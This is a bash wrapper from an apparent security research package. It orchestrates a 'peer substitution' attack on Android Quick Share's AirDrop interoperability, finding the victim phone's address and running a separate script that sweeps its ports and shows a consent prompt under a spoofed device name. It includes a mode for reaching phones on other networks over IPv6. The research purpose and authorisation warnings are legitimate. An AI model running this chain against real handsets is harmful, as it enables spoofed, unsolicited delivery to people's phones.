#!/usr/bin/env bash
# go_chain.sh. Operator-facing wrapper that runs the whole peer substitution
# chain end to end and refuses to declare success on an exit code alone.
#
# Part of the artefact package for the peer substitution experiments against
# com.google.android.mosey (Quick Share AirDrop interoperability).
#
# It creates a timestamped output folder, checks that python3, chain.py and
# inbound_ask.py are present, synthesises a minimal valid JPEG payload if
# payload.jpg is missing, learns the target's address (over the cable with adb,
# or by asking), pings it, prints the three-device operating instructions, runs
# chain.py, and then re-reads chain.json and requires "delivered": true before
# announcing anything. That last check exists because a Ctrl-C once exited 0 and
# produced a false success banner.
#
# The attack itself uses no cable. The cable is used once, before the run, only
# to learn where to aim: a real attacker picks a target off the network, and here
# it is picked by hand.
#
# SAFETY
#   This wrapper drives chain.py, which sweeps roughly fourteen thousand TCP
#   ports on the target and then puts a consent prompt on the handset's screen
#   under a name of the operator's choosing. Run it only against a handset you
#   own, or hold written authorisation to test, on a network you control, and
#   only with the consent of whoever holds the Apple device acting as the
#   doorbell.
#
# REQUIREMENTS
#   bash, python3 and ping. adb is optional and is used only to read the target
#   address. No root on either machine. chain.py and inbound_ask.py must sit
#   beside this script.
#
#   Hardware: the Android handset with Quick Share open and Receiving set to
#   Everyone; one Apple device in radio range to act as the doorbell; and in
#   --far mode a second network. Contacts Only and Self Share give Mosey no
#   device name and it then refuses everything, so those modes cannot be tested.
#
# USAGE
#   bash go_chain.sh                target is on this network
#   bash go_chain.sh --far          target is on somebody else's network
#
#   There are no other flags. Every parameter of the attack itself is a flag of
#   chain.py, which this script invokes with its defaults plus --seconds 420;
#   run "python3 chain.py --help" to see them, or drive chain.py directly.
#
#   --family {inet,inet6}
#       NOT IMPLEMENTED, and named here because its absence is a property of
#       the measurement rather than of the handset. In the non-far branch below
#       the target address is read with "adb shell ip -f inet", which restricts
#       the answer to IPv4, so whenever the cable is in this script can only
#       ever select an IPv4 address. A reviewer who wants the chain to run over
#       IPv6 must edit that line, marked ADDRESS FAMILY IS FIXED TO IPv4 in
#       PART 1, changing "-f inet" to "-f inet6" and the awk pattern from
#       $1=="inet" to $1=="inet6"; or use --far, which prompts for an address
#       of either family; or invoke chain.py directly with an IPv6 --host, which
#       it and inbound_ask.py both handle correctly.
#
# OUTPUT
#   A timestamped folder chain_YYYYmmdd-HHMMSS beside this script, holding
#   log.txt, target.txt and chain.json. The verdict is read from chain.json.
#   Exit status 0 when chain.json says "delivered": true, 1 when the run did
#   not deliver, 2 when a prerequisite failed, 130 when stopped by hand.

set -u
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
STAMP="$(date +%Y%m%d-%H%M%S)"
OUT="$HERE/chain_${STAMP}"; mkdir -p "$OUT"
LOG="$OUT/log.txt"
say(){ echo "$@" | tee -a "$LOG"; }
hr(){ say "----------------------------------------------------------------------"; }
stop(){ say ""; say "STOPPED. $*"; say ""; say "Fix that one thing and run this again."; exit 2; }

# -W is milliseconds on macOS and seconds on Linux, so the flags differ.
case "$(uname -s)" in Darwin) MAC=1 ;; *) MAC=0 ;; esac
ping1(){ if [ "$MAC" = "1" ]; then ping -c 1 -W 1500 -t 3 "$1" >/dev/null 2>&1
         else ping -c 1 -W 2 "$1" >/dev/null 2>&1; fi; }

FAR=0
[ "${1:-}" = "--far" ] && FAR=1

say "======================================================================"
say "THE WHOLE CHAIN, NO CABLE, NO ROOT.   $STAMP"
say "======================================================================"
say "running on: $(uname -s -m)"
[ "$FAR" = "1" ] && say "MODE: victim is NOT on this network. Testing how far it reaches."
say ""

# ============================================================ PART 0
hr
say "PART 0 of 3.  Checks."
command -v python3 >/dev/null 2>&1 || stop "no python3. Run: xcode-select --install"
say "  python3 : $(python3 -V 2>&1)"
[ -f "$HERE/chain.py" ]       || stop "chain.py missing from $HERE"
[ -f "$HERE/inbound_ask.py" ] || stop "inbound_ask.py missing from $HERE"
if [ ! -f "$HERE/payload.jpg" ]; then
  say "  payload : none found, making one"
  python3 - "$HERE/payload.jpg" <<'PY' || stop "could not create a payload"
import sys, zlib, struct
# A small valid JPEG. Content does not matter; it only has to be a real file.
open(sys.argv[1],'wb').write(bytes.fromhex(
 'ffd8ffe000104a46494600010100000100010000ffdb004300'
 + '10'*64 + 'ffc00011080020002003012200021101031101'
 + 'ffc4001f0000010501010101010100000000000000000102030405060708090a0b'
 + 'ffda0008010100003f00' + 'aa'*64 + 'ffd9'))
PY
fi
say "  payload : $(basename "$HERE/payload.jpg"), $(wc -c < "$HERE/payload.jpg" | tr -d ' ') bytes"
say ""

# ============================================================ PART 1
hr
say "PART 1 of 3.  Where is the victim?"
say ""
if [ "$FAR" = "1" ]; then
  say "  FAR MODE. The phone is somewhere else, on somebody else's network."
  say ""
  say "  WHAT THE PERSON WITH THE PHONE MUST DO FIRST, on the phone:"
  say "    Settings > Network and internet > Internet > tap their Wi-Fi > the"
  say "    gear icon. Read the IPv6 addresses. Send you the one that does NOT"
  say "    start with fe80. It will look like 2001:db8:... or 2001:..."
  say ""
  say "  WHY IPv6 AND NOT THE ORDINARY ADDRESS: their phone's ordinary address"
  say "  is a private one, reachable only inside their house. An IPv6 address"
  say "  is globally routable, so if their router does not block it, this Mac"
  say "  can reach it from here. That is the whole experiment."
  say ""
  read -r -p "  the phone's global IPv6 address: " VICTIM
  [ -n "$VICTIM" ] || stop "no address given."
else
  say "  Reading the phone's address over the cable, ONCE, to know where to aim."
  say "  The attack itself uses no cable. Aiming is not attacking: a real"
  say "  attacker picks a target off the network, we are picking ours by hand."
  say ""
  if command -v adb >/dev/null 2>&1 && adb get-state >/dev/null 2>&1; then
    for d in wlan0 wlan1 wlan2; do
      # ADDRESS FAMILY IS FIXED TO IPv4 BY THE LINE BELOW.
      # "ip -f inet" asks the handset for IPv4 addresses only, and the awk
      # pattern then matches only "inet", so whenever the cable is in this
      # script can select nothing but an IPv4 address. Every chain delivery
      # recorded through this wrapper is therefore IPv4 because of this line
      # and not because of any property of the handset: chain.py and
      # inbound_ask.py both handle IPv6 correctly, and inbound_ask.py already
      # takes --iface for the link-local scope. The behaviour is left as it
      # stands so that the published runs remain reproducible exactly as they
      # were made. A reviewer who wants IPv6 must edit this line: change
      # "-f inet" to "-f inet6" and $1=="inet" to $1=="inet6", or skip the
      # cable entirely by using --far, or drive chain.py directly with an
      # IPv6 --host. See the --family note in the usage block at the top.
      VICTIM="$(adb shell ip -f inet addr show $d 2>/dev/null | awk '$1=="inet"{split($2,b,"/");print b[1];exit}' | tr -d '\r')"
      [ -n "${VICTIM:-}" ] && break
    done
  fi
  if [ -z "${VICTIM:-}" ]; then
    say "  Could not read it. On the phone: Settings > Network and internet >"
    say "  Internet > tap your Wi-Fi > the gear icon. Read 'IP address'."
    read -r -p "  the phone's address: " VICTIM
  fi
  [ -n "${VICTIM:-}" ] || stop "no address."
fi
say "  victim: $VICTIM"
# A silent ping is weak evidence: many networks discard ICMP while routing TCP
# normally, so the run carries on either way.
if ping1 "$VICTIM"; then say "  we can reach it: yes"
else say "  we can reach it: no ping reply."
     if [ "$FAR" = "1" ]; then
       say "  >>> That very likely means their router blocks inbound IPv6, which"
       say "  >>> is the usual default. Carrying on, because a clean negative is"
       say "  >>> the result either way and it bounds the attack for the paper."
     else
       say "  >>> Carrying on. Ping may simply be blocked."
     fi
fi
echo "victim=$VICTIM" > "$OUT/target.txt"
say ""

# ============================================================ PART 2
hr
say "PART 2 of 3.  WHAT SOMEBODY HAS TO DO WITH THE PHONE."
say ""
say "  THREE DEVICES, THREE DIFFERENT JOBS. This is where it went wrong last"
say "  time, so read it slowly."
say ""
say "    THE IPHONE  is only a doorbell. Its whole job is to make the Pixel"
say "                open a socket. It is NOT the victim and NOTHING to do"
say "                with the attack will ever appear on the iPhone."
say ""
say "    THE PIXEL   is the victim. EVERYTHING happens on this screen."
say ""
say "    THIS MAC    is the attacker. It never touches the iPhone."
say ""
say "  SO, IN ORDER:"
say "    1. on the PIXEL: Quick Share open, Receiving set to EVERYONE"
say "    2. on the IPHONE: open Share, then AirDrop, wait until the Pixel"
say "       appears, then leave the page. Do not select it and send nothing."
say "       THIS IS NOT THE ATTACK. It only makes the Pixel open its door."
say "    3. NOW STARE AT THE PIXEL and do not touch anything."
say ""
say "  WITHIN ABOUT A MINUTE, A SECOND PROMPT SHOULD APPEAR ON THE PIXEL,"
say "  from a device called:"
say ""
say "        >>>  NOT-A-REAL-DEVICE-1  <<<"
say ""
say "  THAT is us. It is a laptop-shaped thing that does not exist, and it is"
say "  on the Pixel's screen. PHOTOGRAPH IT. Then tap Accept."
say ""
say "  If you see nothing on the Pixel, do step 2 again. AirDropping one photo"
say "  to the Pixel and accepting it also opens the door."
say ""
[ "$FAR" = "1" ] && { say "  In FAR mode the person with the phone does steps 1 to 3 and photographs"; say "  the screen. You will see it here at the same time."; say ""; }
read -r -p "  Press Enter when the phone is ready. " _
say ""

# ============================================================ PART 3
hr
say "PART 3 of 3.  Running. Up to seven minutes. It stops when it succeeds."
say ""
python3 "$HERE/chain.py" --host "$VICTIM" --file "$HERE/payload.jpg" \
    --name "NOT-A-REAL-DEVICE-1" --seconds 420 \
    --deliver "$HERE/inbound_ask.py" --out "$OUT/chain.json" 2>&1 | tee -a "$LOG"
RC=${PIPESTATUS[0]}

say ""
say "======================================================================"
# Do not trust the exit code alone. Read the result file and require it to say
# delivered=true. A Ctrl-C once exited 0 and this block announced a success
# that had not happened.
DELIVERED="$(python3 -c "
import json,sys
try: print('yes' if json.load(open('$OUT/chain.json')).get('delivered') else 'no')
except Exception: print('no')
" 2>/dev/null)"
if [ "$RC" = "130" ]; then
  say "  STOPPED BY HAND. Nothing was delivered and nothing is claimed."
elif [ "$RC" = "0" ] && [ "$DELIVERED" = "yes" ]; then
  say "  THE CHAIN COMPLETED. This is the paper's central claim, demonstrated"
  say "  as one attack instead of argued from two experiments."
  [ "$FAR" = "1" ] && say "  AND IT WORKED FROM OUTSIDE THEIR NETWORK. That is far bigger."
else
  say "  It did not complete. The log above says which rung it reached, and"
  say "  that is a result too. Keep the folder."
fi
say ""
say "  Keep this one folder:  $OUT"
say "  To zip it:  cd \"$HERE\" && zip -r \"chain_${STAMP}.zip\" \"chain_${STAMP}\""
say "======================================================================"
[ "$RC" = "130" ] && exit 130
[ "$RC" = "0" ] && [ "$DELIVERED" = "yes" ] && exit 0
exit 1
